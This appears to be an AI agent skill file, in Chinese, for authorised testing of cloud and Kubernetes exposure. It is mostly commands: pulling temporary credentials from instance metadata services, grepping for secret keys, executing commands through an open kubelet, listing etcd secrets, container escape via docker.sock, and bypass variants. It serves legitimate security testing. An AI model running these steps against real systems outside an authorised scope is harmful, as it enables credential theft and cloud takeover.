---
name: cloud-container-surface
description: 在授权范围内排查云主机与容器编排暴露面时加载：元数据服务 IMDS 取临时凭证、对象存储匿名读写、IAM 提权链、Kubernetes 匿名接口与 RBAC 越权、容器逃逸前置条件及 CI/CD 密钥泄露，附判定标准与证据格式。
license: MIT
---

# 云与容器暴露面

把「能摸到的云资源」拆成六条独立可证路径：IMDS → 凭证、对象存储 → 数据、IAM → 权限、K8s → 工作负载、容器 → 宿主、CI/CD → 供应链。每条路径都要拿到可回放的证明，而不是「配置看起来有点松」。

## 1. 适用与前置

- 已从 Web 侧拿到 SSRF / 命令执行 / 任意文件读，或已获得一枚云内工作负载的执行上下文（Pod、ECS 任务、CI runner）。
- 手上至少有 `TARGET`（内网入口）、`DOMAIN`（云账号或 K8s API 域名）、`PROFILE`（aws cli profile 名）、`SA_TOKEN`（K8s ServiceAccount token）。
- 需要的工具：`curl`、`aws`/`az`/`gcloud`、`kubectl`、`nxc`（netexec）、`docker`；无云 CLI 时全部退化为 `curl`。
- 先确认当前进程身份：`aws sts get-caller-identity --profile PROFILE` 或 `cat /var/run/secrets/kubernetes.io/serviceaccount/namespace`。身份决定后面所有判定的基线。

## 2. 步骤

### 2.1 IMDS：从元数据到临时凭证

```bash
# AWS IMDSv1（无需 token，v2 强制开启时会 401）
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
# AWS IMDSv2：先换 token（TTL 上限 21600 秒）
TOKEN=$(curl -s -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' \
  http://169.254.169.254/latest/api/token)
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/
# IPv6 端点（v6-only 子网里 v4 不通时必须换）
curl -s "http://[fd00:ec2::254]/latest/meta-data/"
# Azure：缺 Metadata: true 直接 400
curl -s -H 'Metadata: true' 'http://169.254.169.254/metadata/instance?api-version=2021-02-01'
curl -s -H 'Metadata: true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
# GCP：缺 Metadata-Flavor: Google 直接 403
curl -s -H 'Metadata-Flavor: Google' \
  http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# 容器侧旁路：ECS 任务角色 / Lambda runtime
curl -s http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
```

IMDSv2 与 v1 的差别落在「能不能用一条 GET 拿到凭证」：v1 只需 GET，SSRF 一次请求即可；v2 要求 `PUT /latest/api/token` 并携带 `X-aws-ec2-metadata-token` 头，纯 SSRF 通常拿不到，需要 PUT 方法可控或 CRLF 注入。逐家端点与请求头见 `${SKILL_DIR}/references/imds-matrix.md`。

### 2.2 对象存储：列举、读取、写入

```bash
# S3（WSTG-CONF-09 的 list/get/write 三探针）
curl -s "https://BUCKET.s3.amazonaws.com/" | head -c 400
curl -s "https://BUCKET.s3.amazonaws.com/KEY"
curl -s -o /dev/null -w '%{http_code}\n' -X PUT -d 'artex-probe' \
  "https://BUCKET.s3.amazonaws.com/artex-probe.txt"
# Azure Blob：容器级公共读会返回 <EnumerationResults>
curl -s "https://ACCOUNT.blob.core.windows.net/CONTAINER?restype=container&comp=list"
# GCS
curl -s "https://storage.googleapis.com/storage/v1/b/BUCKET/o?maxResults=5"
# 签名 URL：看时长与范围，再改路径重放验证签名是否绑定对象
curl -s "SIGNED_URL" -o /dev/null -w '%{http_code}\n'
```

有凭证时直接核对配置：`aws s3api get-bucket-acl --bucket BUCKET --profile PROFILE`、`aws s3api get-bucket-policy --bucket BUCKET --profile PROFILE`、`gsutil iam get gs://BUCKET`。桶策略里出现 `"Principal": "*"` 或 `AllUsers`/`allAuthenticatedUsers` 是重点。

### 2.3 IAM：枚举与提权链

```bash
aws iam list-attached-user-policies --user-name USER --profile PROFILE
aws iam list-user-policies --user-name USER --profile PROFILE
aws iam list-roles --profile PROFILE --query 'Roles[].RoleName'
# 判断 iam:PassRole + 某个可执行服务能否拼成提权
aws iam simulate-principal-policy --policy-source-arn ARN --profile PROFILE \
  --action-names iam:PassRole ec2:RunInstances lambda:CreateFunction
aws sts assume-role --role-arn ROLE_ARN --role-session-name artex --profile PROFILE
# 密钥出现在环境变量 / CI 变量 / 构建产物里
env | grep -iE 'AWS_|AZURE_|GOOGLE_|TOKEN|SECRET|PASSWORD'
grep -rInE '(AKIA|ASIA)[0-9A-Z]{16}' . --include='*.yml' --include='*.yaml' --include='*.env'
```

`iam:PassRole` 单独不可用，必须配一个能把角色交给运行时的动作（`ec2:RunInstances`、`lambda:CreateFunction`、`glue:CreateDevEndpoint`、`cloudformation:CreateStack`）。`ec2:RunInstances` 还要看是否受 `iam:PassedToService` 条件限制。

### 2.4 Kubernetes

```bash
# 匿名 API：未开匿名认证时应为 401/403
curl -sk https://K8S_API:6443/version
curl -sk https://K8S_API:6443/api/v1/namespaces/default/pods
# 容器内 SA token 挂载点
ls -l /var/run/secrets/kubernetes.io/serviceaccount/
SA_TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -sk -H "Authorization: Bearer $SA_TOKEN" https://kubernetes.default.svc/api/v1/pods
# 权限自检：先列，再点测危险 verb
kubectl auth can-i --list --token="$SA_TOKEN" --server=https://K8S_API:6443 --insecure-skip-tls-verify
kubectl auth can-i create pods/exec -n NS --token="$SA_TOKEN" --server=https://K8S_API:6443 --insecure-skip-tls-verify
kubectl auth can-i get secrets -n NS --token="$SA_TOKEN" --server=https://K8S_API:6443 --insecure-skip-tls-verify
# kubelet 10250（匿名开启时 /pods 返回 PodList）
curl -sk https://NODE_IP:10250/pods
curl -sk -X POST https://NODE_IP:10250/run/NS/POD/CONTAINER -d 'cmd=id'
# etcd 2379
curl -s http://ETCD_IP:2379/version
ETCDCTL_API=3 etcdctl --endpoints=http://ETCD_IP:2379 get /registry/secrets --prefix --keys-only
```

RBAC 逐项核对清单（动词 × 资源 × 危险组合）见 `${SKILL_DIR}/references/k8s-rbac-checklist.md`。

### 2.5 容器逃逸前置条件

逃逸不是「有 CAP_SYS_ADMIN 就成功」，先把四个前置条件分别取证：

```bash
cat /proc/1/cgroup                    # 是否在容器内、cgroup v1/v2
capsh --print | grep -i cap_sys_admin
ls -l /var/run/docker.sock            # 存在且可读写 = 等价宿主 root
mount | grep -E 'hostPath|/var/lib/kubelet|/host'
cat /proc/self/status | grep -i seccomp
docker -H unix:///var/run/docker.sock ps
```

- `privileged: true`：`capsh --print` 显示完整 cap 集合，且 `/dev` 可见宿主设备。
- `docker.sock` 挂载：只要能连 socket，就能 `docker run -v /:/host` 落地。注意挂载为只读不改变 API 可写性。
- `hostPath`：`mount` 里出现宿主目录；判定要区分只读挂载与可写挂载。
- `CAP_SYS_ADMIN`：可 `mount` cgroup、可 `unshare`；缺 seccomp 限制时才可用。
- cgroup release_agent / `notify_on_release`：仅 cgroup v1 且 `CAP_SYS_ADMIN` 成立时可行。

### 2.6 CI/CD

```bash
gh api repos/OWNER/REPO/actions/secrets          # 只回名字，不回值
gh api repos/OWNER/REPO/actions/runners          # 自托管 runner 是否对 fork PR 开放
# OIDC trust policy：sub 过宽即可被任意分支/PR 换取角色
aws iam get-role --role-name ROLE --query 'Role.AssumeRolePolicyDocument' --profile PROFILE
```

三条重点：`pull_request_target` + 检出 fork 代码 = runner 上执行不可信代码；自托管 runner 挂在公开仓库 = 任意人拿到 runner 身份；OIDC 的 `sub` 写成 `repo:ORG/*` 或 `repo:ORG/REPO:*` = 任意分支都能换到云角色。

## 3. 判定标准

| 路径 | 算证明 | 算误报 |
|---|---|---|
| IMDS | 拿到 `AccessKeyId`/`SecretAccessKey`/`Token` 且 `aws sts get-caller-identity` 回验出角色 ARN | 401/403；只读到 hostname、ami-id 等非敏感字段；返回页是 WAF 或代理伪造的 HTML |
| 对象存储 | 匿名 list 返回 `<ListBucketResult>`/`<EnumerationResults>`；PUT 后 GET 回读内容一致 | `AccessDenied`；PUT 返回 200 但回读 403 或内容不一致（CDN 空壳） |
| IAM | simulate 返回 `allowed`，且 `assume-role`/实际调用成功 | 只有 `iam:PassRole` 而没有接收角色的动作；被 SCP 或 permission boundary 挡住 |
| K8s 匿名 | 200 且返回 `kind: PodList`/`SecretList` 等真实资源 | 401/403；仅 `/version` 可读不算问题 |
| RBAC | `auth can-i` 为 yes 且实际 `kubectl get` 成功 | 只在 `--list` 里出现但不落在目标 namespace；被 admission policy 拒绝 |
| 容器逃逸 | 能读到/写到宿主路径（与容器内 `/etc/hostname` 对比区分），或从容器内起一个挂宿主的容器 | 仅有 `CAP_SYS_ADMIN` 但 seccomp 拦 mount；`docker.sock` 只读且无权限 |
| CI/CD | 能证明不可信输入到达 runner 或 OIDC 换取成功 | 只在日志里出现变量名；secrets 值被平台掩码且无法外带 |

## 4. 变体

- **IMDS 被封**：换 `http://[fd00:ec2::254]`、`http://instance-data`、DNS 重绑定到 `169.254.169.254`；限制目标 IP 的场景用 302 跳转或 gopher 带自定义头（Azure/GCP 需要头，纯 GET SSRF 拿不到）。
- **对象存储被 CDN 前置**：直接打源站域名 `BUCKET.s3.REGION.amazonaws.com`，绕过 `X-Cache` 命中的伪 403。
- **K8s 无 SA token**：`automountServiceAccountToken: false` 时改走 kubelet 10250、或 Pod 内 `/proc/1/environ`、或节点上的 containerd socket。
- **逃逸被拦**：优先找 `hostPath` 只读 + 可写 emptyDir 的组合，或用 `pods/exec` 进入特权 Pod 而不是从当前 Pod 逃逸。
- **CI 无 fork 权限**：转向 `workflow_run` 链、缓存投毒、`ACTIONS_ALLOW_UNSECURE_COMMANDS`、以及 runner 上残留的 `~/.aws` 与 `_work` 目录。

## 5. 证据与产出

每条路径落四件套：原始请求（curl 全文含头）、原始响应（截断到关键字段但保留状态码与长度）、身份上下文（调用者 ARN / SA 名与 namespace / runner 名）、环境指纹（region、account id、cluster 版本、镜像 digest）。

- 凭证类证据只保留前 4 位与后 4 位，中间打码；同时记录凭证的 `Expiration`。
- 对象存储写入验证统一用 `artex-probe-<8位随机>.txt`，验证后立即 `DELETE`，并在证据里记录删除请求。
- K8s 证据要带 `kubectl auth can-i --list` 的原始输出，它是「权限从哪来」的唯一凭据。

## 6. 边界

只在任务已登记的授权范围内动作，域名、账号、集群以任务资产表为准。破坏性验证保持最小可逆：只创建带随机后缀的探针对象并删除，不改桶策略、不删 Pod、不改 RBAC、不 detach 任何 IAM 策略；需要证明写权限时优先写到自己新建的路径而不是覆盖既有对象。

## 7. 参考

- `${SKILL_DIR}/references/imds-matrix.md` — 各家 IMDS 端点、必需请求头、SSRF 变体
- `${SKILL_DIR}/references/k8s-rbac-checklist.md` — RBAC 动词/资源危险组合与自检清单

### 延伸阅读（仅链接）

- https://gtfobins.github.io/
- https://github.com/swisskyrepo/InternalAllTheThings
